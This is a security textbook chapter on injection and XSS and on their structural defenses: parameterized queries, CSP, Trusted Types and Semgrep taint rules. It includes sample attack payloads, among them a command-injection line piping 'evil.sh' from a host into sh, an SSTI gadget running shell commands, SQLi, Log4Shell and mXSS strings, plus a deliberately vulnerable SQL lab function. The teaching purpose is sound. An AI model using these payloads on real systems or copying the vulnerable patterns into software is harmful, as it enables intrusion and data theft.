# Chapter 21: Injection & Client-Side Code Execution (SQLi, XSS & Beyond)

> **Part:** Part V — Application, Web & API Security
> **Thesis:** Server-side injection and client-side XSS (OWASP A05:2025) are manifestations of one root flaw—concatenating untrusted data into executable grammars—and are permanently solved only by structural separation and type-safe sinks.
> **Target Depth:** Graduate Textbook + Senior Security Engineering Reference (~4,800 words)
> **Prerequisites:** Chapter 20 (Web Model & Origin Isolation) | **Sets Up:** Chapter 24 (SAST/Taint Rules), Chapter 28 (Prompt Injection Comparison)

---

Whenever a program constructs a database query, shell command, template expression, LDAP filter, or HTML DOM fragment by concatenating untrusted user strings directly into a syntax-bearing command string, the boundary between **data** and **code** collapses. A single stray quote (`'`), semicolon (`;`), double-brace (`{{7*7}}`), or `<svg/onload=...>` promotes passive user input into active control instructions executed with the application's or browser's full privileges. That single root failure—**OWASP A05:2025 Injection**—accounts for decades of devastating breaches from classic SQL injection to modern template RCE and DOM-based Cross-Site Scripting (XSS).

Because ad-hoc input blacklists and regex sanitizers fail persistently against encoding tricks and browser parser mutations, modern AppSec replaces filtering with **structural separation**: parameterized protocol bindings (`SQL`), argument-vector execution (`execve`/`shell=False`), context-aware framework auto-escaping, **Strict Nonce CSP**, **Trusted Types**, and CI **taint analysis (`Semgrep`)** banning dangerous sinks outright.

---

## 21.1 Server-Side Injection Families

Unifying backend injections around grammar separation reveals why every injection class shares the same root defect—and the same structural cure.

```mermaid
flowchart LR
    subgraph Unsafe["Vulnerable Concatenation (Data + Code Mixed)"]
        In1["Untrusted Input:<br/>' OR '1'='1"] -->|"String Format / f-string"| Str["SELECT * FROM users WHERE name='' OR '1'='1'"]
        Str -->|"Single Parser Reads Both"| Exec1["Parser Executes Attacker Logic"]
    end

    subgraph Safe["Structural Separation (Parameterized / Typed Sink)"]
        In2["Untrusted Input:<br/>' OR '1'='1"] -->|"Bound Strictly as Leaf Literal Data"| Bind["Wire Protocol Bind Parameter ($1)"]
        AST["Pre-compiled Query Plan:<br/>SELECT * FROM users WHERE name = $1"] --> Exec2["DB Evaluates $1 Strictly as Literal String"]
        Bind --> Exec2
    end
```

### 21.1.1 SQL Injection (In-Band, Blind, Second-Order) & Parameterized Queries

**What.** **SQL Injection (SQLi, CWE-89)** occurs when untrusted input alters the parse tree of a SQL statement:
- **In-Band (UNION / Error-based):** Attacker appends `UNION SELECT username, password_hash FROM users--` or triggers verbose DB error messages to exfiltrate rows directly in the HTTP response.
- **Blind (Boolean / Time-Based):** When no rows or errors display, the attacker extracts secrets bit by bit via conditional latency (`AND CASE WHEN substr(password,1,1)='a' THEN pg_sleep(3) ELSE 0 END`) or out-of-band DNS lookups.
- **Second-Order SQLi:** Input is stored safely via parameterized `INSERT` during registration (`username = "admin'--"`) and later interpolated unsafely into a background billing or audit report query (`f"SELECT * FROM logs WHERE user='{row.username}'"`), detonating asynchronously when an admin or cron job runs the report.

**Why (Formal & Adversarial Lens).** Escaping quotes (`replace("'", "''")`) fails silently across character encodings (`GBK` multibyte `0xbf27` consumes a preceding backslash), numeric contexts (`WHERE id = {user_id}` has *no* quotes), and second-order database reads. **Parameterized queries (prepared statements)** solve SQLi structurally because the SQL AST is compiled by the database engine *before* bound parameters travel separately in binary protocol frames—making it impossible for parameter bytes to mutate SQL keywords, clauses, or operator precedence.

**How.** Always use driver-level parameterized placeholders (`$1`, `?`, `%s` passed as a separate tuple/struct argument—never Python `f"..."` or `%` string formatting). Because SQL **identifiers** (table names, column names in `ORDER BY {sort_col}`, `ASC`/`DESC` directions) cannot be bound as SQL parameters, validate dynamic sort/filter identifiers strictly against a hardcoded enum allowlist (`ALLOWED_COLS = {"created_at", "amount"}`) and map the validated enum key to a static SQL literal.

**Edge Cases & Failure Modes.** Three subtle pitfalls reintroduce SQLi even in teams that use ORMs: (1) **client-side emulated prepares** (older MySQL/PDO defaults) that quietly fall back to string escaping unless `ATTR_EMULATE_PREPARES = false` is configured; (2) **stored procedures** that accept parameterized inputs safely at the call boundary and then execute `EXEC('SELECT ... ' + @input)` dynamically inside the database; and (3) **ORM raw escape hatches** (`Model.objects.extra()`, `sequelize.literal()`, `text(f"...")`) that bypass query-builder parameterization completely.

---

### 21.1.2 NoSQL, OS Command, LDAP & Server-Side Template Injection (SSTI)

**What.** Replacing SQL with JSON document stores, templates, or CLI wrappers merely swaps the target grammar:

| Injection Family | Vulnerable Pattern | Classic Exploit Payload | Structural Safe API / Defense |
|---|---|---|---|
| **SQL Injection** | `cur.execute(f"SELECT ... '{u}'")` | `' UNION SELECT ...--` | Parameterized bind queries + enum allowlist for `ORDER BY` |
| **NoSQL (MongoDB)** | Passing raw JSON body `db.users.find(req.json)` | `{"user": "admin", "pw": {"$ne": ""}}` or `$where` JS | Typed schema (`Pydantic` `str` validation) rejecting dict/operator keys (`$*`) |
| **OS Command (CMDi)** | `subprocess.run(f"convert {fn}", shell=True)` | `file.png; curl evil.sh \| sh` | `subprocess.run(["/usr/bin/convert", "--", fn], shell=False)` (direct `execve` argv!) |
| **SSTI (Jinja2/Twig)** | `Template("Hello " + user_name).render()` | `{{ self.__init__.__globals__.__builtins__['__import__']('os').popen('id').read() }}` | Render static template files with context vars (`render_template("hi.html", name=u)`); never compile user strings as templates! |
| **LDAP Injection** | `f"(uid={username})"` | `*)(uid=*))(\|(uid=*` | Escape LDAP filter metacharacters (`\2a`, `\28`, `\29`, `\5c`, `\00` RFC 4515) via library helpers |

**Why (Formal & Adversarial Lens).** Notice **OS Command Injection (`shell=True`)** and **NoSQL Operator Injection**: passing a raw dictionary parsed from JSON directly into `collection.find_one({"email": body["email"], "password": body["password"]})` lets an attacker send `{"$gt": ""}` as JSON instead of a string, bypassing password authentication without typing a single SQL keyword. In **Server-Side Template Injection (SSTI)**, template sandboxes (such as Jinja2 `SandboxedEnvironment`) are notoriously fragile: passing user text into `Template(user_input)` exposes Python object-graph traversal gadgets (`().__class__.__mro__[1].__subclasses__()`) that escalate directly to arbitrary command execution.

**How.** Validate every request body against strict typed schemas (`Pydantic`/`Zod` enforcing `isinstance(x, str)` and rejecting unexpected object types), ban `shell=True`, `os.system`, `eval`, and `Template(f"...")` globally via Semgrep rules (Section 21.3), and pass `--` end-of-options markers before user-derived filenames in CLI invocations (`git`, `rg`, `tar`, `convert`) to prevent **argument injection** (such as a filename starting with `--upload-pack=...` or `--checkpoint-action=exec=...`).

**Edge Cases & Failure Modes.** Even with `shell=False`, calling an interpreter directly (`["sh", "-c", user_cmd]` or `["python3", "-c", expr]`) reintroduces full shell/code injection; likewise, **CSV/Formula Injection** in exported spreadsheets (`=CMD|' /C calc'!A0`) and **Expression Language (EL/SpEL/OGNL) Injection** in Java logging or validation frameworks (the exact root cause of **Log4Shell, `CVE-2021-44228`** via `${jndi:ldap://...}` lookup interpolation) show that *any* string-evaluated DSL in a logging, config, or templating layer is an injection sink.

---

### 21.1.3 Structural Defenses: Safe APIs, Type-Safe Builders & Least-Privilege DB Roles

**What.** Rather than asking individual developers to remember escaping rules on every pull request, high-maturity security teams eliminate injection classes through **paved-road safe APIs** (type-safe query builders, tagged template literals, compile-time checked SQL) paired with least-privilege runtime isolation on the database and OS execution layer.

**Why (Formal & Adversarial Lens).** Defense-in-depth ensures that even if a single injection flaw slips into a legacy endpoint, blast radius remains tightly bounded. When an application connects to PostgreSQL as the `postgres` superuser, a single SQL injection escalates immediately to host remote code execution via `COPY ... TO PROGRAM`; when it connects as a minimal schema-scoped role with Row-Level Security (Chapter 12.2.3) and zero filesystem or DDL privileges, exploitation cannot read OS files, spawn shells, or cross tenant rows.

**How.** Adopt compile-time or typed query APIs (`SQLAlchemy` Core/ORM bound expressions, Rust `sqlx::query!`, Java `jOOQ`, Go `sqlc` generating typed Go methods directly from static `.sql` files), enforce separate migration vs. runtime DB credentials (revoking `CREATE`, `DROP`, `COPY ... FROM/TO PROGRAM`, `xp_cmdshell`, `LOAD_FILE`, and `CREATE FUNCTION` from runtime roles), and isolate untrusted document/media parsers (`ImageMagick`, `ffmpeg`, `poppler`) inside seccomp/Landlock or gVisor sandboxes (Chapter 14).

**Edge Cases & Failure Modes.** Automated ORM convenience features can mask subtle traps: Rails/Django/GraphQL dynamic filter builders that map user-supplied JSON keys straight into ORM attribute paths (`?filter[owner__password_hash__startswith]=a`) turn benign query builders into **ORM Leak / Blind Data Extraction** channels even when zero SQL injection occurs; explicitly allowlist filterable fields on every public search endpoint.

---

## 21.2 Cross-Site Scripting (XSS) & Client-Side Execution

On the client side, **Cross-Site Scripting (XSS)** lets an attacker execute arbitrary JavaScript inside a victim user's authenticated browser origin—reading API responses, harvesting CSRF tokens, altering DOM payment targets, or exercising WebCrypto/DPoP keys directly inside the live session.

### 21.2.1 Reflected, Stored, DOM-Based & Mutation XSS (mXSS)

**What.** XSS arises across four distinct delivery paths:
1. **Reflected XSS:** Server echoes unencoded query/request input immediately in HTML (`Search results for: <script>alert(1)</script>`).
2. **Stored XSS:** Attacker saves malicious markup into a database (user bio, support ticket, SVG upload) that executes inside every subsequent victim's browser—frequently targeting high-privilege internal support or moderation consoles (**Blind XSS**).
3. **DOM-Based XSS:** Client-side JavaScript reads an untrusted source (`location.hash`, `location.search`, `postMessage` data) and passes it straight into an executable sink (`element.innerHTML = ...`, `eval(...)`, `location.href = userUrl` with `javascript:alert(1)`).
4. **Mutation XSS (mXSS):** An application runs an HTML sanitizer on the server (or outdated `DOMPurify` config), passes safe-looking HTML into `div.innerHTML = sanitized`, and the browser's HTML5 parser **mutates** foreign namespace trees (`<svg>`, `<math>`, `<style>`, `<noscript>`) during re-serialization—turning benign text inside `<noscript>` or `<math><mtext>` into live `<img src=x onerror=alert(1)>` execution.

**Why (Formal & Adversarial Lens).** The browser embeds *five separate nested parsers* (HTML, XML/SVG/MathML, CSS, JavaScript, and URLs) with non-idempotent serialization semantics (`parse(serialize(parse(x))) != parse(x)`). Any sanitizer built on regular expressions—or parsing HTML on the server with a slightly different tree-construction state machine than the client browser—breaks systematically under namespace-switching mXSS payloads and DOM Clobbering (injecting `<form id="config"><input name="apiUrl">` to overwrite global JavaScript variables).

**How.** Eliminate raw HTML construction wherever possible by rendering structured data through text nodes (`element.textContent = value`, never `innerHTML`), enforcing strict `Content-Type: application/json` + `X-Content-Type-Options: nosniff` on API responses, serving user-uploaded SVGs/HTML from a separate sandboxed origin (Chapter 20.1.1) or with `Content-Disposition: attachment`, and relying on browser-native sanitization (`DOMPurify` kept current, or the emerging W3C `Element.setHTML()` Sanitizer API) strictly when rich markup is unavoidable.

**Edge Cases & Failure Modes.** Even `HttpOnly` session cookies (Chapter 10) do **not** stop an XSS attacker from hijacking the user's account: JavaScript running inside the victim's origin can issue authenticated `fetch()` requests to change the user's email, mint API keys, or trigger passkey-bypassing recovery flows directly from the victim's live browser session. Treat every XSS on an authenticated origin as full session takeover.

---

### 21.2.2 Context-Aware Output Encoding & Modern Frameworks (React/Angular/Vue)

**What.** Encoding `<` to `&lt;` stops injection inside an HTML **body** (`<div>USER</div>`), yet fails inside an unquoted HTML attribute (`<div class=USER>` broken by `onmouseover=alert(1)`), a `<script>` literal (`var x = 'USER'` broken by `</script><script>...` because the HTML parser terminates the script block before the JS parser runs), or a URL `href` (`<a href="USER">` broken by `javascript:alert(document.domain)` without a single `<` or `>`).

**Why (Formal & Adversarial Lens).** Because HTML documents compose multiple grammars inside one byte stream, the safe escaping transform is strictly a function of the **syntactic insertion context** (HTML element body, quoted attribute, CSS property, JS string literal, URL scheme/query). Hand-rolling a single global `escapeHtml()` helper inevitably leaves non-HTML contexts exposed—particularly Server-Side Rendering (SSR) hydration blobs (`window.__INITIAL_STATE__ = ...`) where unescaped `</script>` or Unicode line separators (`\u2028`) break out of JSON literals straight into executable script context.

**How.** Rely on modern declarative frameworks (`React` JSX, `Angular`, `Vue`, `Go html/template`, `Jinja2 autoescape=True`) that perform **context-aware encoding automatically**, while locking down every escape hatch:
- Ban `dangerouslySetInnerHTML`, `v-html`, `[innerHTML]`, `bypassSecurityTrustHtml`, `document.write`, and `eval` via ESLint/Semgrep CI rules.
- Validate all user-supplied URLs explicitly for `scheme in ("http", "https")` using a real URL parser (`new URL(...)` / `urlparse`) before rendering `<a href=...>` or calling `window.location.assign(...)`—rejecting `javascript:`, `vbscript:`, and `data:` URIs.
- Serialize SSR hydration JSON with `<`, `>`, `&`, and `/` escaped (`\u003c`, `\u003e`, `\u0026`) or store JSON inside `<script type="application/json">` data blocks read via `JSON.parse(el.textContent)`.
- Whenever rich user-submitted HTML (emails or WYSIWYG docs) must render, sanitize with the latest **DOMPurify** inside the browser DOM or isolate it on a separate sandbox origin (Chapter 20.1.1).

**Edge Cases & Failure Modes.** Watch for **React prop spreading** (`<div {...userJson} />`), which lets an attacker inject `{"dangerouslySetInnerHTML": {"__html": "<img src=x onerror=...>"}}` directly into JSX if untrusted objects are spread onto DOM elements, and **Angular/Vue client-side template injection** when server-rendered HTML injects raw user input inside a framework-mounted template root (`ng-app` / `#app`).

---

### 21.2.3 Content Security Policy (Nonce/Hash Strict CSP) & Trusted Types

**What.** Even if an XSS injection bug slips past code review, **Strict CSP** and **Trusted Types** provide structural browser containment:
1. **Strict CSP (Nonce/Hash-based):** Legacy host-allowlist CSP (`script-src 'self' https://cdn.jsdelivr.net`) is routinely bypassed via JSONP endpoints, AngularJS template gadgets, or user uploads hosted on allowlisted CDNs. **Strict CSP** eliminates host allowlists completely by tagging legitimate `<script>` blocks with a fresh CSPRNG **per-response cryptographic nonce** (or exact SHA-256 hash for static bundles) plus `'strict-dynamic'` so trusted scripts can load dependencies cleanly:

```http
Content-Security-Policy: script-src 'nonce-<256bit_random_per_request>' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; require-trusted-types-for 'script';
```

2. **Trusted Types (W3C DOM Sink Lock):** Enforced via `require-trusted-types-for 'script'`, Trusted Types disable raw string assignments to all ~60 dangerous browser DOM XSS sinks (`innerHTML`, `document.write`, `eval`, `script.src`) globally—forcing callers to pass opaque typed objects (`TrustedHTML`, `TrustedScriptURL`) produced strictly by centrally audited policy factories (`trustedTypes.createPolicy(...)`).

**Why (Formal & Adversarial Lens).** Empirical studies (Weichselbaum et al., CCS 2016) proved that over 94% of real-world host-allowlist CSP deployments were trivially bypassable via hosted JSONP or library gadgets. Switching from *location-based trust* ("any script from this CDN") to *cryptographic capability trust* ("only scripts carrying this unguessable per-request nonce, plus DOM sinks accepting only typed sanitizer outputs") converts browser XSS defense from a losing allowlist game into a strong containment boundary.

**How.** Roll out Strict CSP + Trusted Types safely in two stages: first deploy `Content-Security-Policy-Report-Only` with `report-to` telemetry (`Reporting-Endpoints`) to identify inline event handlers (`onclick="..."`) and third-party loaders; migrate inline scripts to nonce-tagged external modules and wrap remaining DOM writes in a minimal allowlisted `trusted-types` policy set (`trusted-types dompurify app-loader;`), then flip the header to enforcing mode.

**Edge Cases & Failure Modes.** Never reuse a static CSP nonce across requests or cache a nonce-bearing HTML page on a shared CDN (an attacker reads the cached nonce once and injects `<script nonce=LEAKED>`). Generate a fresh $\ge 128$-bit CSPRNG nonce strictly on uncached dynamic responses, include `base-uri 'none'` so injected `<base href="https://evil.com">` tags cannot hijack relative `<script src="/app.js">` URLs, and remember that **CSP does not stop CSS injection or dangling-markup exfiltration** if `style-src` or `img-src` allows arbitrary external hosts.

---

## 21.3 Program Analysis for Injection Discovery

Manual auditing cannot keep pace with thousands of PRs per week; automated taint analysis catches injection flows before merge.

### 21.3.1 Static Taint Analysis, AST Pattern Matching & Interprocedural Dataflow

**What.** **Static Taint Analysis** models injection discovery as graph reachability across a program's Abstract Syntax Tree (AST) and Dataflow Graph:
- **Sources:** Untrusted entry points (`request.args`, `request.json`, `req.query`, `os.environ` from webhooks).
- **Sanitizers / Validators:** Functions that structurally neutralize taint (`int(...)`, `bleach/DOMPurify`, parameterized bind wrappers).
- **Sinks:** Dangerous execution grammars (`cursor.execute`, `subprocess.run(..., shell=True)`, `eval`, `innerHTML`).

If an un-sanitized dataflow path connects a **Source** to a **Sink**, the analyzer flags a high-confidence finding.

**Why (Formal & Adversarial Lens).** Pattern-only grep rules drown engineers in false positives because they flag `cursor.execute(query)` even when `query` is a hardcoded constant. Interprocedural taint analysis (used in **CodeQL**, **Semgrep Pro**, and **Joern**) tracks dataflow across function calls, object fields, and variable reassignments, reducing noise by an order of magnitude while pinpointing exact source-to-sink witness traces that developers can fix immediately.

**How.** Below is a real **Semgrep taint rule (`semgrep-sqli-cmdi.yaml`)** that tracks untrusted FastAPI/Flask parameters across local variable assignments into raw SQL or shell sinks—ignoring safe parameterized calls:

```yaml
# semgrep-sqli-cmdi.yaml
rules:
  - id: python-tainted-raw-sql
    mode: taint
    languages: [python]
    severity: ERROR
    message: "Untrusted user input reaches raw SQL execution without parameterization (CWE-89)."
    pattern-sources:
      - pattern: request.args.get(...)
      - pattern: request.query_params.get(...)
      - pattern: await $REQ.json()
    pattern-sanitizers:
      - pattern: int(...)
    pattern-sinks:
      - pattern: $CUR.execute($SQL, ...)
      - pattern-not: $CUR.execute("...", (...))
      - pattern-not: $CUR.execute("...", {...})

  - id: python-ban-shell-true
    languages: [python]
    severity: ERROR
    message: "subprocess called with shell=True enables OS command injection (CWE-78)."
    pattern: subprocess.$FUNC(..., shell=True, ...)
```

**Edge Cases & Failure Modes.** Static taint analysis faces classic **precision vs. recall** limits across dynamic dispatch, reflection, ORMs, and microservice boundaries (an HTTP call to an internal queue breaks intra-service taint tracking). Pair interprocedural taint rules with **paved-road banned-sink lints** (forbidding `shell=True` and raw `execute(f"...")` outright regardless of source reachability).

---

### 21.3.2 Dynamic Taint Tracking & Interactive Testing (IAST)

**What.** **IAST (Interactive Application Security Testing)** instruments language runtimes (JVM bytecode agents, V8/Node hooks, .NET CLR profilers, Python import hooks) inside staging or CI integration-test environments. Rather than guessing control flow statically, the agent marks incoming HTTP parameters, headers, and cookies with runtime taint metadata and intercepts every sensitive sink (`PreparedStatement`, `Runtime.exec`, DOM template emitters), alerting the instant untrusted bytes reach a sink without passing through an approved sanitizer.

**Why (Formal & Adversarial Lens).** Static analyzers struggle with reflection, dependency injection containers, dynamically registered Express/Spring routes, and polyglot serialization pipelines, whereas black-box DAST scanners (Chapter 24.3.2) often fail to trigger blind or second-order injections unless a payload produces a visible HTTP error. IAST bridges both worlds: it observes *exact* runtime values arriving at database and OS sinks with full stack traces, cutting false positives dramatically while detecting blind SQLi and second-order sinks during normal functional QA traffic.

**How.** Attach an IAST agent strictly in **pre-production CI / QA environments** (never in latency-sensitive production pods unless using lightweight eBPF sampling), drive coverage with existing Playwright/Pytest end-to-end suites plus OpenAPI fuzzing harnesses, and correlate IAST stack traces back to exact PR diffs.

**Edge Cases & Failure Modes.** IAST has **zero visibility into unexecuted code paths**—if an admin-only debug endpoint or edge-case error handler is never exercised during QA tests, IAST remains blind to it. Furthermore, taint propagation can break across **implicit control-flow dependencies** (e.g., mapping input characters through lookup tables or base64/JSON re-encoding) or across external message brokers (`Kafka`/`Redis`) unless distributed trace-context taint propagation is enabled.

---

### 21.3.3 Context-Free Grammars & Parser-Safe Serialization

**What.** Fundamentally, every injection class succeeds when untrusted strings cross between formal grammars without **context-free parse-tree encapsulation**. In formal language theory, if a program builds a structured tree $T$ directly from trusted production rules and attaches untrusted strings strictly as terminal leaf tokens (as in prepared SQL statements, `execve` argv vectors, Protobuf messages, or React JSX virtual DOM trees), untrusted data can never introduce new non-terminal productions or alter the AST structure.

**Why (Formal & Adversarial Lens).** Whenever a system serializes an AST to text and re-parses it downstream (classic *stringly-typed* composition—building SQL, HTML, GraphQL, or shell commands via string interpolation), it surrenders structural guarantees to the downstream parser's edge cases. Even **JSON** and **YAML** exhibit parser differentials when different languages disagree on duplicate keys, Unicode escapes, or unsafe YAML constructors (`yaml.load` executing arbitrary Python objects via `!!python/object/apply`).

**How.** Design internal and external interfaces around **schema-enforced binary or typed AST formats** (Protobuf, gRPC, Cap'n Proto, typed SQL query compilers, safe `yaml.safe_load` / strict JSON parsers), keep template compilation strictly build-time rather than runtime, and enforce Unicode escaping of `<`, `>`, and `&` whenever JSON must be embedded inside HTML `<script>` contexts.

**Edge Cases & Failure Modes.** Remember Chapter 28's critical contrast: **natural-language LLM prompts have no formal context-free grammar separating instructions from data**! While prepared statements and JSX ASTs permanently solve SQLi and XSS at the parser level, LLM prompt injection remains structurally harder precisely because transformer attention processes system instructions and untrusted document tokens inside the same continuous token stream—requiring architectural privilege isolation (Chapter 28.2) rather than syntax escaping alone.

---

## 21.4 Case Study, Lab & Research Frontier

### 21.4.1 Case Study: MOVEit SQLi (CVE-2023-34362) & Google's Trusted Types Rollout

**MOVEit Transfer Mass SQL Injection (`CVE-2023-34362`, 2023).** In May 2023, the Cl0p ransomware group exploited an unauthenticated zero-day SQL injection vulnerability in Progress Software's widely deployed MOVEit Transfer managed file-transfer appliance, compromising **over 2,700 organizations and tens of millions of individuals** within days. Attackers bypassed authentication by injecting crafted HTTP headers (`X-siLock-Transaction`) into legacy ASP.NET/VB string-concatenated SQL queries, escalated to `.aspx` web-shell execution (`LEMURLOOT`), and mass-exfiltrated sensitive customer archives before patches rolled out—demonstrating that a single unparameterized legacy query on an internet-facing edge appliance can trigger global third-party supply-chain fallout.

**Google's Empirical Elimination of DOM XSS via Trusted Types.** Conversely, Google demonstrated structural class eradication across massive codebases (Search, Gmail, Cloud Console): after noticing DOM XSS remained stubbornly common despite React/Closure templates and Strict CSP, Google rolled out **Trusted Types** (`require-trusted-types-for 'script'`) across internal apps—restricting `innerHTML`/`script.src` sinks exclusively to ~0.1% security-reviewed policy factories. Within two years, **DOM XSS rates dropped to near zero across Trusted-Types-enforced services**, proving that locking down sinks at the runtime/compiler boundary outperforms endless developer security training.

---

### 21.4.2 Engineering Lab: Exploiting SQLi/mXSS, Deploying Strict CSP & Writing Semgrep Taint Rules

**Objective.** Inside `labs/ch21-sqli-mxss-csp/`, (1) exploit a SQLite second-order/direct string-concatenated SQL query and observe an mXSS/DOM sink vulnerability, (2) remediate cleanly with parameterized queries, URL-scheme validation, Strict Nonce CSP, and Trusted Types headers, and (3) execute `semgrep` against both files verifying `semgrep-sqli-cmdi.yaml` catches the vulnerable pattern and passes the hardened file!

**Setup.** Using Python 3.12 (`pytest==8.3.4`, `semgrep==1.102.0`):

```python
# ch21_injection_lab.py
import html, sqlite3, subprocess
from urllib.parse import urlparse

def init_db() -> sqlite3.Connection:
    conn = sqlite3.connect(":memory:")
    conn.execute("CREATE TABLE users (id INTEGER PRIMARY KEY, username TEXT, role TEXT, secret TEXT)")
    conn.execute("INSERT INTO users VALUES (1, 'alice', 'user', 'alice_secret'), (2, 'admin', 'admin', 'MASTER_KEY_99')")
    return conn

def vulnerable_lookup(conn: sqlite3.Connection, username: str) -> list[tuple]:
    # VULNERABLE SQLi (CWE-89)
    query = f"SELECT username, role, secret FROM users WHERE username = '{username}'"
    return conn.execute(query).fetchall()

def hardened_lookup(conn: sqlite3.Connection, username: str) -> list[tuple]:
    # SAFE: Parameterized bind placeholder separates SQL AST from literal data!
    return conn.execute(
        "SELECT username, role, secret FROM users WHERE username = ?", (username,)
    ).fetchall()

def safe_render_profile_link(display_name: str, website_url: str, csp_nonce: str) -> tuple[str, dict]:
    parsed = urlparse(website_url.strip())
    safe_href = html.escape(website_url, quote=True) if parsed.scheme in ("http", "https") else "#"
    safe_name = html.escape(display_name, quote=True)
    body = (
        f'<a href="{safe_href}">{safe_name}</a>'
        f'<script nonce="{csp_nonce}">console.log("loaded");</script>'
    )
    headers = {
        "Content-Security-Policy": (
            f"script-src 'nonce-{csp_nonce}' 'strict-dynamic'; "
            "object-src 'none'; base-uri 'none'; require-trusted-types-for 'script'"
        )
    }
    return body, headers

def safe_run_tool(filename: str) -> list[str]:
    # SAFE: shell=False + '--' option terminator prevents CMDi & argument injection!
    return ["echo", "--", filename]
```

Now write `test_ch21_injection.py`:

```python
# test_ch21_injection.py
import secrets
from ch21_injection_lab import init_db, vulnerable_lookup, hardened_lookup, safe_render_profile_link

def test_sqli_exploit_and_parameterized_fix():
    conn = init_db()
    # Exploit leaks admin MASTER_KEY_99 via tautology!
    leaked = vulnerable_lookup(conn, "' OR '1'='1")
    assert len(leaked) == 2 and any("MASTER_KEY_99" in row for row in leaked)

    # Parameterized lookup treats payload as literal username -> returns empty []!
    assert hardened_lookup(conn, "' OR '1'='1") == []
    assert hardened_lookup(conn, "alice")[0][0] == "alice"

def test_xss_url_scheme_and_strict_csp():
    nonce = secrets.token_urlsafe(16)
    body, hdrs = safe_render_profile_link("<img src=x onerror=alert(1)>", "javascript:alert(1)", nonce)
    assert "<img" not in body
    assert "javascript:" not in body
    assert f"'nonce-{nonce}'" in hdrs["Content-Security-Policy"]
    assert "require-trusted-types-for 'script'" in hdrs["Content-Security-Policy"]
```

**Verification.** Run `.venv/bin/pytest -q test_ch21_injection.py`, and validate the Semgrep rule locally (`semgrep --config semgrep-sqli-cmdi.yaml ch21_injection_lab.py`) confirming it catches `vulnerable_lookup` cleanly while passing `hardened_lookup`.

---

### 21.4.3 MS Exercises & PhD Open Problems

#### MS Applied & Analytical Exercises

1. **mXSS Namespace-Confusion Trace:** Trace step by step how an HTML5 parser transforms `<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>">` when serialized and re-parsed via `innerHTML`, explaining why regex sanitizers and stale server-side HTML parsers miss it.
2. **Dynamic `ORDER BY` Hardening:** Write a parameterized FastAPI/SQLite search endpoint supporting arbitrary user-selected `sort_by`, `sort_dir`, and `limit` without permitting SQLi or error-based inference.
3. **Semgrep SSTI & NoSQL Rule:** Author two custom Semgrep rules catching (a) `jinja2.Template(...)` constructed from non-literal strings, and (b) FastAPI handlers forwarding raw `dict` request bodies directly into `pymongo` `.find()`.

#### PhD Open Research Problems

1. **Sound Polyglot Taint Analysis Across Microservices:** Modern apps chain TypeScript frontends, Python/Go APIs, GraphQL schemas, and SQL/Redis backends. How can inter-service contract summaries compose static taint tracking across service boundaries without sacrificing precision?
2. **Provably Safe Template & DOM Compilation:** Can static type systems (extending Trusted Types and contextual auto-escaping engines) enforce formal noninterference / grammar-confinement proofs for rich client-side web components at zero runtime overhead?

---

## Key Takeaways

- **Separate executable grammar from data structurally:** Use parameterized SQL queries (`$1`/`?`), typed schema allowlists for dynamic identifiers, `subprocess(..., shell=False)` + `--` for OS commands, and strict Pydantic/Zod types against NoSQL operator injection.
- **Audit context-aware encoding and framework escape hatches:** Auto-escaping templates fail in `javascript:` URLs and raw DOM sinks; reject dangerous URL schemes explicitly and ban `dangerouslySetInnerHTML`.
- **Deploy Strict Nonce CSP + Trusted Types:** Drop brittle host allowlists in favor of per-response `'nonce-...' 'strict-dynamic'`, `base-uri 'none'`, and `require-trusted-types-for 'script'`.
- **Enforce sink bans with SAST taint rules:** Wire Semgrep rules into CI so raw SQL formatting and `shell=True` fail pull requests before merge.
